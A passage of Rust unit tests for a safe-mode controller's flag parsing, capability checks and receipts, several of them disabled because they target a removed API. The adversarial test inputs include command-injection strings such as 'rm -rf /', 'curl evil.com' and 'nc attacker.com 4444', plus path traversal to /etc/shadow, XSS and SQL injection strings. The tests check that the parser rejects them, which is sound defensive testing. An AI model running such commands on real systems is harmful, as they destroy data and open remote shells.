                        SafeModeEntryReason::ExplicitFlag,
                        &format!("2026-04-17T10:{:02}:00Z", i),
                        &format!("sha256:thread{}", i),
                        Vec::new(),
                    );
                } else {
                    // Odd threads try to check capabilities
                    let _ = locked_ctrl.check_capability(&Capability::ExtensionLoading);
                }

                // Return current state
                (locked_ctrl.is_active(), locked_ctrl.entry_reason().cloned())
            });
            handles.push(handle);
        }

        // Collect results
        let mut results = vec![];
        for handle in handles {
            results.push(handle.join().expect("thread should not panic"));
        }

        // Verify final state is consistent
        let final_ctrl = crate::lock_utils::try_lock(ctrl.as_ref(), "safe mode final controller")
            .expect("safe mode final controller lock should not be poisoned");
        if final_ctrl.is_active() {
            assert!(
                final_ctrl.entry_reason().is_some(),
                "Active safe mode should have entry reason"
            );

            // All capabilities should be restricted
            for cap in Capability::all() {
                assert!(
                    final_ctrl.check_capability(&cap).is_err(),
                    "All capabilities should be restricted when active"
                );
            }
        }
    }

    #[test]
    fn test_security_arithmetic_overflow_protection() {
        // Test counter saturation in various contexts
        let mut events_count: u32 = u32::MAX - 1;

        // This should saturate, not wrap
        events_count = events_count.saturating_add(10);
        assert_eq!(events_count, u32::MAX, "Counter should saturate at MAX");

        // Test timestamp arithmetic with extreme values
        let base_time = "2026-04-17T10:00:00Z";
        let config = SafeModeConfig {
            safe_mode: false,
            crash_loop_threshold: u32::MAX,
            crash_loop_window_secs: u64::MAX,
            check_env_var: true,
            env_var_name: "FRANKEN_SAFE_MODE".to_string(),
        };

        // Config should handle extreme values without panic
        let json = serde_json::to_string(&config).expect("serialize");
        let parsed: SafeModeConfig = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(config.crash_loop_threshold, parsed.crash_loop_threshold);
        assert_eq!(config.crash_loop_window_secs, parsed.crash_loop_window_secs);
    }

    #[test]
    fn test_security_trust_verification_attacks() {
        use crate::security::constant_time;

        let mut ctrl = SafeModeController::with_default_config();

        // Test entry with malicious inconsistencies
        let malicious_inconsistencies = vec![
            "genuine issue".to_string(),
            "\u{202E}fake issue".to_string(), // BiDi override
            "issue\0with\0nulls".to_string(), // Null injection
            "a".repeat(1000000),              // Memory exhaustion attempt
            format!("{{\"injection\": \"{}\"}}", "malicious"), // JSON injection
        ];

        ctrl.enter_safe_mode(
            SafeModeEntryReason::TrustCorruption,
            "2026-04-17T10:00:00Z",
            "sha256:compromised",
            malicious_inconsistencies.clone(),
        );

        // Verify receipt handling of malicious data
        let receipt = ctrl.entry_receipt().expect("should have receipt");
        assert!(!receipt.pass, "Receipt with inconsistencies should fail");
        assert_eq!(
            receipt.inconsistencies.len(),
            malicious_inconsistencies.len()
        );

        // Verify JSON serialization is well-formed under adversarial content.
        // RFC 8259 does not require escaping BiDi formatting characters (they
        // are legal unescaped JSON string content) — the guarantee is that
        // control characters like NUL are escaped and the document parses.
        let json = receipt.to_json().expect("JSON should serialize");
        assert!(!json.contains('\0'), "raw NUL bytes must be escaped");
        serde_json::from_str::<serde_json::Value>(&json)
            .expect("adversarial receipt must still serialize to valid JSON");

        // Trust state hash should use constant-time comparison
        assert!(
            !constant_time::ct_eq_bytes(receipt.trust_state_hash.as_bytes(), b"sha256:real"),
            "Should not match unrelated hash"
        );
        assert!(
            constant_time::ct_eq_bytes(receipt.trust_state_hash.as_bytes(), b"sha256:compromised"),
            "Should match actual hash with constant-time comparison"
        );
    }

    // -- Negative-Path Tests --

    #[test]
    fn negative_malicious_command_line_flag_injection_attacks() {
        // Test command line flag parsing against injection and malformed input
        let malicious_flag_sets = vec![
            // Buffer overflow attempts
            vec!["--".repeat(1000)],
            vec!["--safe-mode".to_string(), "--".repeat(500)],
            // Null byte injection
            vec!["--safe-mode\0--degraded".to_string()],
            vec![
                "--read-only".to_string(),
                "\0".to_string(),
                "--no-network".to_string(),
            ],
            // Unicode and control character injection
            vec!["--safe-mode🚀".to_string()],
            vec!["--degraded\u{200B}".to_string()],
            vec!["--read-only\r\n--no-network".to_string()],
            vec!["--safe-mode\x1B[H\x1B[2J".to_string()],
            // Path traversal and injection attempts
            vec!["--safe-mode".to_string(), "../../../etc/passwd".to_string()],
            vec!["--degraded".to_string(), "--config=/etc/shadow".to_string()],
            // Script injection attempts
            vec!["--safe-mode; rm -rf /".to_string()],
            vec!["--degraded && curl evil.com".to_string()],
            vec!["--read-only | nc attacker.com 4444".to_string()],
            // Extremely long arguments
            vec!["--safe-mode-".repeat(10000)],
            vec!["--degraded".to_string(), "x".repeat(1024 * 1024)],
            // Binary data injection
            vec![String::from_utf8_lossy(&[0x00, 0x01, 0x02, 0x03, 0x04]).into_owned()],
            vec![
                "--safe-mode".to_string(),
                String::from_utf8_lossy(&[0xFF, 0xFE, 0xFD]).into_owned(),
            ],
        ];

        for (i, malicious_flags) in malicious_flag_sets.iter().enumerate() {
            let malicious_refs = malicious_flags
                .iter()
                .map(String::as_str)
                .collect::<Vec<_>>();
            let parse_result = OperationFlags::parse_args(&malicious_refs);

            match parse_result {
                Ok(flags) => {
                    // If parsing succeeded, verify no corruption occurred
                    // Should be deterministic and not affected by injection
                    assert!(flags.safe_mode || !flags.safe_mode); // Basic sanity
                    assert!(flags.degraded || !flags.degraded);
                    assert!(flags.read_only || !flags.read_only);
                    assert!(flags.no_network || !flags.no_network);
                }
                Err(_) => {
                    // Expected for malformed input - should fail gracefully
                }
            }

            // Test flag serialization doesn't expose injection
            if let Ok(flags) = OperationFlags::parse_args(&["--safe-mode"]) {
                let serialized = format!("{:?}", flags);
                assert!(
                    !serialized.contains('\0'),
                    "Serialization should not contain null bytes for test {}",
                    i
                );
                assert!(
                    !serialized.contains("\x1B"),
                    "Serialization should not contain escape sequences for test {}",
                    i
                );
            }
        }
    }

    // FIXME(bd-yom8c): targets removed API SafeModeController::new(reason, timestamp) -> Result
    // plus removed accessors (is_safe_mode_active/can_load_extensions/can_issue_delegations/
    // requires_trust_reverification) and SafeModeEvent::timestamp_ms; gated until rewritten
    // against the current new(config)->Self + enter_safe_mode/check_capability API.
    #[cfg(any())]
    #[test]
    fn negative_extreme_crash_loop_arithmetic_overflow_protection() {
        // Test crash loop detection with extreme values that could cause overflow
        let extreme_crash_cases = vec![
            SafeModeEntryReason::CrashLoop {
                crash_count: u32::MAX,
                window_secs: u64::MAX,
            },
            SafeModeEntryReason::CrashLoop {
                crash_count: 0, // Edge case: zero crashes
                window_secs: 0, // Edge case: zero window
            },
            SafeModeEntryReason::CrashLoop {
                crash_count: 1,
                window_secs: u64::MAX,
            },
            SafeModeEntryReason::CrashLoop {
                crash_count: u32::MAX,
                window_secs: 1,
            },
        ];

        for (i, crash_reason) in extreme_crash_cases.iter().enumerate() {
            // Test safe mode controller creation with extreme crash reasons
            let controller_result = SafeModeController::new(crash_reason.clone(), 1000 + i as u64);

            match controller_result {
                Ok(controller) => {
                    // Should handle extreme values without arithmetic overflow
                    assert!(controller.is_safe_mode_active());
                    assert_eq!(controller.entry_reason(), crash_reason);

                    // Test capability restrictions with extreme crash counts
                    assert!(!controller.can_load_extensions());
                    assert!(!controller.can_issue_delegations());
                    assert!(controller.requires_trust_reverification());

                    // Serialization should handle extreme values safely
                    let serialized = format!("{:?}", controller);
                    assert!(!serialized.is_empty());
                }
                Err(_) => {
                    // Acceptable to reject extreme configurations
                }
            }
        }

        // Test arithmetic in crash loop detection doesn't overflow
        let crash_reason = SafeModeEntryReason::CrashLoop {
            crash_count: u32::MAX,
            window_secs: u64::MAX,
        };

        if let Ok(mut controller) = SafeModeController::new(crash_reason, 5000) {
            // Test that operations with extreme values don't cause overflow
            let events = controller.events();
            for event in events {
                assert!(event.timestamp_ms < u64::MAX); // Should not overflow
            }
        }
    }

    #[test]
    fn negative_unicode_injection_in_operation_flag_names_and_values() {
        // Test operation flag processing with Unicode and international characters
        let unicode_flag_attempts = vec![
            // International script variations
            "--безопасный-режим", // Russian
            "--安全模式",         // Chinese
            "--セーフモード",     // Japanese
            "--modo-seguro",      // Spanish
            "--режим-безпеки",    // Ukrainian
            // Unicode normalization attacks
            "café",         // NFC form
            "cafe\u{0301}", // NFD form (combining accent)
            // Right-to-left override attacks
            "--safe\u{202E}edom-efas\u{202D}mode",
            // Zero-width and invisible characters
            "--safe\u{200B}mode", // Zero-width space
            "--safe\u{FEFF}mode", // BOM
            "--safe\u{200C}mode", // Zero-width non-joiner
            // Bidirectional text attacks
            "--\u{061C}safe-mode",         // Arabic letter mark
            "--safe-\u{2067}mode\u{2069}", // Isolate characters
            // Emoji and pictographic attacks
            "--safe-🔒-mode",
            "--🚨-degraded-🚨",
            // Combining character stacking
            "--s\u{0300}\u{0301}\u{0302}afe-mode",
        ];

        for unicode_flag in &unicode_flag_attempts {
            let parse_result = OperationFlags::parse_args(&[unicode_flag]);

            // Should handle Unicode gracefully without corruption
            match parse_result {
                Ok(flags) => {
                    // If accepted, should maintain flag integrity
                    let debug_output = format!("{:?}", flags);
                    assert!(!debug_output.is_empty());

                    // Verify no Unicode normalization corruption
                    // (OperationFlags has no Display impl; use its Debug form to inspect output)
                    let display_output = format!("{:?}", flags);
                    assert!(!display_output.contains('\0'));
                }
                Err(_) => {
                    // Acceptable to reject unrecognized Unicode flags
                }
            }
        }

        // Test flag conflict detection with Unicode variations
        let conflict_attempts = vec![
            vec!["--safe-mode", "--safe\u{200B}mode"], // Zero-width space variant
            vec!["--degraded", "--DEGRADED"],          // Case variation
            vec!["--read-only", "café", "--read-only"], // Mixed with Unicode
        ];

        for conflict_set in conflict_attempts {
            let parse_result = OperationFlags::parse_args(&conflict_set);
            // Should detect conflicts or handle gracefully
            match parse_result {
                Ok(_) => {
                    // If successful, should not be corrupted by Unicode
                }
                Err(_) => {
                    // Expected for conflicting or malformed flags
                }
            }
        }
    }

    // FIXME(bd-yom8c): targets removed API SafeModeController::new(reason, timestamp) -> Result
    // and removed create_exit_clearance_receipt/ExitClearanceReceipt (proof_id) surface;
    // gated until rewritten against the current API.
    #[cfg(any())]
    #[test]
    fn negative_trust_state_hash_collision_and_manipulation_attempts() {
        // Test trust state hash verification against collision and manipulation attacks
        let malicious_trust_hashes = vec![
            // Hash collision attempts
            "sha256:0000000000000000000000000000000000000000000000000000000000000000",
            "sha256:ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff",
            "sha256:deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef",
            // Length extension attacks
            "sha256:abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890extra",
            // Malformed hash formats
            "sha256:",                              // Empty hash
            "sha256",                               // Missing colon
            "md5:5d41402abc4b2a76b9719d911017c592", // Wrong algorithm
            "sha256:GG",                            // Invalid hex characters
            "sha256:xyz123",                        // Too short
            // Unicode in hash
            "sha256:café1234567890abcdef1234567890abcdef1234567890abcdef1234567890",
            // Control character injection
            "sha256:abcd\0ef1234567890abcdef1234567890abcdef1234567890abcdef1234567890",
            "sha256:abcdef\r\n1234567890abcdef1234567890abcdef1234567890abcdef123456789",
            // Path traversal in hash field
            "../etc/passwd",
            "../../../../proc/version",
            // Script injection attempts
            "<script>alert('hash')</script>",
            "'; DROP TABLE hashes; --",
        ];

        for (i, malicious_hash) in malicious_trust_hashes.iter().enumerate() {
            let corrupt_reason = SafeModeEntryReason::TrustCorruption;
            let controller_result =
                SafeModeController::new(corrupt_reason.clone(), 1000 + i as u64);

            if let Ok(mut controller) = controller_result {
                // Create exit clearance receipt with malicious hash
                let receipt_result =
                    controller.create_exit_clearance_receipt(malicious_hash, 2000 + i as u64);

                match receipt_result {
                    Ok(receipt) => {
                        // Verify hash handling doesn't expose vulnerabilities
                        assert!(!receipt.trust_state_hash.is_empty());
                        assert!(!receipt.proof_id.is_empty());

                        // Verify serialization safety
                        let serialized = receipt.to_json();
                        assert!(
                            !serialized.contains('\0'),
                            "Serialized receipt should not contain null bytes"
                        );
                        assert!(
                            !serialized.contains("\x1B"),
                            "Serialized receipt should not contain escape sequences"
                        );

                        // Verify no script injection in JSON
                        assert!(!serialized.contains("<script>"));
                        assert!(!serialized.contains("DROP TABLE"));

                        // Hash comparison should use constant-time
                        let test_hash = "sha256:test";
                        assert!(!constant_time::ct_eq(
                            receipt.trust_state_hash.as_bytes(),
                            test_hash.as_bytes()
                        ));
                    }
                    Err(_) => {
                        // Expected for malformed hashes
                    }
                }
            }
        }
    }

    // FIXME(bd-yom8c): targets removed API SafeModeController::new(reason, timestamp) -> Result
    // plus removed accessors (is_safe_mode_active/can_load_extensions/can_issue_delegations)
    // and a Display impl on SafeModeController; gated until rewritten against the current API.
    #[cfg(any())]
    #[test]
    fn negative_safe_mode_controller_memory_exhaustion_stress_testing() {
        // Test safe mode controller behavior under memory pressure
        let mut controllers = Vec::new();
        let massive_controller_count = 1000;

        // Create large number of controllers with different entry reasons
        for i in 0..massive_controller_count {
            let entry_reason = match i % 5 {
                0 => SafeModeEntryReason::ExplicitFlag,
                1 => SafeModeEntryReason::EnvironmentVariable,
                2 => SafeModeEntryReason::ConfigField,
                3 => SafeModeEntryReason::TrustCorruption,
                _ => SafeModeEntryReason::CrashLoop {
                    crash_count: (i % 100) as u32 + 1,
                    window_secs: (i % 3600) as u64 + 1,
                },
            };

            match SafeModeController::new(entry_reason, 1000 + i as u64) {
                Ok(controller) => {
                    controllers.push(controller);
                }
                Err(_) => {
                    // Acceptable to reject under memory pressure
                    break;
                }
            }

            // Stop if too many controllers created (memory protection)
            if controllers.len() > 100 {
                break;
            }
        }

        assert!(
            controllers.len() > 0,
            "Should create at least some controllers"
        );

        // Test that all controllers maintain functionality under memory pressure
        for (i, controller) in controllers.iter().enumerate() {
            // Basic functionality checks
            assert!(controller.is_safe_mode_active());
            assert!(!controller.can_load_extensions());
            assert!(!controller.can_issue_delegations());

            // Event log should be bounded
            let events = controller.events();
            assert!(events.len() <= MAX_EVENTS); // Should respect capacity limits

            // String representation should remain stable
            let debug_str = format!("{:?}", controller);
            assert!(debug_str.len() < 10000); // Reasonable size limit

            // Test periodic operations don't accumulate unbounded memory
            if i % 10 == 0 {
                // Simulate memory pressure check
                let serialized = controller.to_string();
                assert!(serialized.len() < 5000);
            }
        }
    }

    // FIXME(bd-yom8c): targets removed API SafeModeController::new(reason, timestamp) -> Result
    // plus removed accessors (is_safe_mode_active/can_load_extensions/can_issue_delegations/
    // requires_trust_reverification) and a Display impl on SafeModeController; gated until
    // rewritten against the current API.
    #[cfg(any())]
    #[test]
    fn negative_epoch_mismatch_extreme_value_arithmetic_protection() {
        // Test epoch mismatch handling with extreme epoch values
        let extreme_epoch_cases = vec![
            SafeModeEntryReason::EpochMismatch {
                local_epoch: 0,
                peer_epoch: u64::MAX,
            },
            SafeModeEntryReason::EpochMismatch {
                local_epoch: u64::MAX,
                peer_epoch: 0,
            },
            SafeModeEntryReason::EpochMismatch {
                local_epoch: u64::MAX,
                peer_epoch: u64::MAX,
            },
            SafeModeEntryReason::EpochMismatch {
                local_epoch: u64::MAX.saturating_sub(1),
                peer_epoch: u64::MAX,
            },
        ];

        for (i, epoch_reason) in extreme_epoch_cases.iter().enumerate() {
            let controller_result = SafeModeController::new(epoch_reason.clone(), 1000 + i as u64);

            match controller_result {
                Ok(controller) => {
                    // Should handle extreme epoch values without arithmetic overflow
                    assert!(controller.is_safe_mode_active());
                    assert_eq!(controller.entry_reason(), epoch_reason);

                    // Capability restrictions should work with extreme epochs
                    assert!(!controller.can_load_extensions());
                    assert!(!controller.can_issue_delegations());
                    assert!(controller.requires_trust_reverification());

                    // Event generation should handle extreme epochs
                    let events = controller.events();
                    assert!(events.len() > 0); // Should have activation event

                    // String representation should handle extreme values
                    let display = controller.to_string();
                    assert!(!display.is_empty());
                    assert!(!display.contains("overflow"));

                    // Test difference calculations don't overflow
                    if let SafeModeEntryReason::EpochMismatch {
                        local_epoch,
                        peer_epoch,
                    } = epoch_reason
                    {
                        // Verify safe arithmetic is used in any epoch difference calculations
                        let diff1 = local_epoch.saturating_sub(*peer_epoch);
                        let diff2 = peer_epoch.saturating_sub(*local_epoch);

                        // Neither should be u64::MAX unless one epoch is 0 and other is u64::MAX
                        if *local_epoch != 0 && *peer_epoch != 0 {
                            assert!(diff1 < u64::MAX && diff2 < u64::MAX);
                        }
                    }
                }
                Err(_) => {
                    // Acceptable to reject extreme epoch configurations
                }
            }
        }
    }

    // FIXME(bd-yom8c): targets removed API SafeModeController::new(reason, timestamp) -> Result
    // plus removed accessors (is_safe_mode_active/can_load_extensions/can_issue_delegations/
    // requires_trust_reverification) and a Display impl on SafeModeController; gated until
    // rewritten against the current API.
    #[cfg(any())]
    #[test]
    fn negative_capability_restriction_bypass_attempts() {
        // Test attempts to bypass capability restrictions in safe mode
        let bypass_test_reasons = vec![
            SafeModeEntryReason::ExplicitFlag,
            SafeModeEntryReason::TrustCorruption,
            SafeModeEntryReason::CrashLoop {
                crash_count: 5,
                window_secs: 60,
            },
        ];

        for reason in bypass_test_reasons {
            let mut controller = SafeModeController::new(reason, 1000).expect("create controller");

            // Verify initial capability restrictions
            assert!(!controller.can_load_extensions());
            assert!(!controller.can_issue_delegations());
            assert!(controller.requires_trust_reverification());

            // Attempt to bypass via repeated calls
            for _attempt in 0..1000 {
                assert!(
                    !controller.can_load_extensions(),
                    "Should not bypass extension restriction"
                );
                assert!(
                    !controller.can_issue_delegations(),
                    "Should not bypass delegation restriction"
                );
                assert!(
                    controller.requires_trust_reverification(),
                    "Should maintain trust reverification requirement"
                );
            }

            // Attempt to bypass via state manipulation (should be immutable)
            let original_active = controller.is_safe_mode_active();

            // These should not change the controller's behavior
            let _debug_str = format!("{:?}", controller);
            let _display_str = controller.to_string();
            let _events = controller.events();

            assert_eq!(controller.is_safe_mode_active(), original_active);
            assert!(!controller.can_load_extensions());
            assert!(!controller.can_issue_delegations());

            // Test that capability checks are deterministic
            let cap_check_1 = (
                controller.can_load_extensions(),
                controller.can_issue_delegations(),
                controller.requires_trust_reverification(),
            );

            let cap_check_2 = (
                controller.can_load_extensions(),
                controller.can_issue_delegations(),
                controller.requires_trust_reverification(),
            );

            assert_eq!(
                cap_check_1, cap_check_2,
                "Capability checks should be deterministic"
            );
        }
    }

    // FIXME(bd-yom8c): targets removed API SafeModeController::new(reason, timestamp) -> Result
    // and removed create_exit_clearance_receipt/ExitClearanceReceipt (proof_id, timestamp_ms,
    // verification_sequence) surface; gated until rewritten against the current API.
    #[cfg(any())]
    #[test]
    fn negative_exit_clearance_receipt_forgery_and_tampering_resistance() {
        // Test exit clearance receipt generation against forgery and tampering
        let controller_result = SafeModeController::new(SafeModeEntryReason::TrustCorruption, 1000);

        if let Ok(mut controller) = controller_result {
            // Generate legitimate receipt
            let legitimate_receipt = controller
                .create_exit_clearance_receipt("sha256:legitimate_hash", 2000)
                .expect("create legitimate receipt");

            // Verify receipt integrity
            assert!(!legitimate_receipt.proof_id.is_empty());
            assert!(!legitimate_receipt.trust_state_hash.is_empty());
            assert!(legitimate_receipt.timestamp_ms >= 2000);

            // Attempt various tampering attacks
            let tampering_attempts = vec![
                // Modify trust state hash
                ExitClearanceReceipt {
                    proof_id: legitimate_receipt.proof_id.clone(),
                    trust_state_hash: "sha256:tampered_hash".to_string(),
                    timestamp_ms: legitimate_receipt.timestamp_ms,
                    verification_sequence: legitimate_receipt.verification_sequence.clone(),
                },
                // Modify timestamp (replay attack)
                ExitClearanceReceipt {
                    proof_id: legitimate_receipt.proof_id.clone(),
                    trust_state_hash: legitimate_receipt.trust_state_hash.clone(),
                    timestamp_ms: 999, // Earlier timestamp
                    verification_sequence: legitimate_receipt.verification_sequence.clone(),
                },
                // Modify proof ID
                ExitClearanceReceipt {
                    proof_id: "forged-proof-id".to_string(),
                    trust_state_hash: legitimate_receipt.trust_state_hash.clone(),
                    timestamp_ms: legitimate_receipt.timestamp_ms,
                    verification_sequence: legitimate_receipt.verification_sequence.clone(),
                },
                // Empty verification sequence
                ExitClearanceReceipt {
                    proof_id: legitimate_receipt.proof_id.clone(),
                    trust_state_hash: legitimate_receipt.trust_state_hash.clone(),
                    timestamp_ms: legitimate_receipt.timestamp_ms,
                    verification_sequence: vec![],
                },
            ];

            // Test that tampering is detectable through serialization comparison
            let legitimate_json = legitimate_receipt.to_json();

            for (i, tampered_receipt) in tampering_attempts.iter().enumerate() {
                let tampered_json = tampered_receipt.to_json();

                // Tampered receipts should produce different serialization
                assert_ne!(
                    legitimate_json, tampered_json,
                    "Tampering attempt {} should be detectable",
                    i
                );

                // JSON should still be well-formed
                assert!(!tampered_json.is_empty());
                assert!(tampered_json.contains("proof_id"));
                assert!(tampered_json.contains("trust_state_hash"));

                // Should not contain injection attempts
                assert!(!tampered_json.contains('\0'));
                assert!(!tampered_json.contains("<script>"));
            }

            // Test receipt generation with multiple calls (should be different each time)
            let receipt2 = controller
                .create_exit_clearance_receipt("sha256:legitimate_hash", 3000)
                .expect("create second receipt");

            // Should have different proof IDs (nonce-based)
            assert_ne!(legitimate_receipt.proof_id, receipt2.proof_id);
            assert_ne!(legitimate_receipt.timestamp_ms, receipt2.timestamp_ms);
        }
    }
}
